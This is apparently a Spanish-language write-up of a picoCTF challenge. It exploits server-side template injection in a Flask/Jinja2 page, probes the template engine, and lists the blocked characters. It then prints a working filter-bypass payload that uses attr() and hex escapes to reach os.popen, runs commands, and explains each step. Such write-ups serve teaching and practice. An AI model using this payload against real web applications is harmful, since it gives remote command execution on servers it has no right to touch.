En esta nos presentan una web donde podemos meter un input que luego se mostrara en pantalla. 
Pobramos la tipica
```
{{7*7}}
```
vemos que imprime 49 por ende tenemos SSTI.
Nos basamos en PayLoadAllTheThings https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md que tiene una tablita sobre como diferenciar los distintos frameworks
si probamos 
```
{{7*'7'}}
```
vemos que se imprime 777777 por ende podemos deducir que es twig o jinja2. Dado al ctf SSTI que era en python, me inclino a que debe ser jinja2.

Bueno ahora el tema esta en que hay caracteres prohibidos y vi que estan prohibidos los siguientes

```
\
_
.
[
]
```
por ende no podemos usar simplemente el payload del anterior CTF.

Probe cosas del estilo
```
{{ dump(app) }}
{{config}}
{{ getattr(config, "items")() }}
{{ ''.join(['i','t','e','m','s']) }} → aunque este esta prohibido por el . pero esta bueno tener en cuenta el join
{{ config | attr(''.join(['i','t','e','m','s']))() }}
{{self}}
{{globals}}
```

pero no funcionaron o dieron info inutil en este caso.
**El {{config}} esta bueno revisarlo porque nos da info sobre si la web tiene debug activado y otras configuraciones.**

Buscando en internet vi que se puede reescribir los simbolos como codigos hexadecimales ascii, por ejemplo

```
\x5f -> _
\x2e -> .
\x5b -> [
\x5d -> ]
```
si probamos poner el input
```
{{'\x5f'}}
```
vemos que se imprime _ por consola, por ende podemos reescribir el payload con estos simbolos.

```
{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}

---con ayuda de chat gpt--->
{{ 
  config
  | attr('\x5f\x5fclass\x5f\x5f')
  | attr('\x5f\x5finit\x5f\x5f')
  | attr('\x5f\x5fglobals\x5f\x5f')
  | attr('\x5f\x5fgetitem\x5f\x5f')('os')
  | attr('popen')('ls')
  | attr('read')()
}}
- Usa `attr()` en lugar de `.`
    
- Usa `\x5f` en lugar de `_`
    
- Usa `__getitem__('os')` en vez de `['os']`
```
Usamos el attr y getitem porque en **Jinja2** no podés usar `\x2e, \x5b, \x5d` directamente para invocar atributos como si fuera el punto (`.`) por **cómo está diseñado el parser del lenguaje de plantillas**. 
*Estos elementos ascii solo pueden interpretarse como strings, por ende tenemos que intentar reescribir las clases o elementos que buscamos como strings.*

Con esto ya tenemos para encontrar la flag, si colocamos el script vemos que nos devuelve 
```
 __pycache__ app.py flag requirements.txt
```
por ende imprimimos el contenido de ese flag y obtenemos 

```
picoCTF{sst1_f1lt3r_byp4ss_8b534b82}
```


Dejo explicacion del payload:
### Paso 1: `config`

- Es un objeto de configuración de Flask (`flask.Config`).
    
- Ejemplo: `{ 'DEBUG': False, 'SECRET_KEY': None, ... }`

### Paso 2: `config.__class__`

- Obtenemos la clase del objeto `config`.

### Paso 3: `. __init__`

- Accedemos al método `__init__` de esa clase.

### Paso 4: `. __globals__`

- Accedemos al diccionario de variables globales donde se definió esa función (`__init__`).
    
- Este es el **contexto completo de Python en tiempo de ejecución**.

### Paso 5: `['os']` → mediante `__getitem__`

- Accedemos al módulo `os` del diccionario usando `__getitem__`.

### Paso 6: `os.popen('ls')`

- Ejecuta el comando `ls` y devuelve un **objeto de archivo (file-like object)** con la salida.

### Paso 7: `.read()`

- Leemos la salida del comando `ls` como texto.
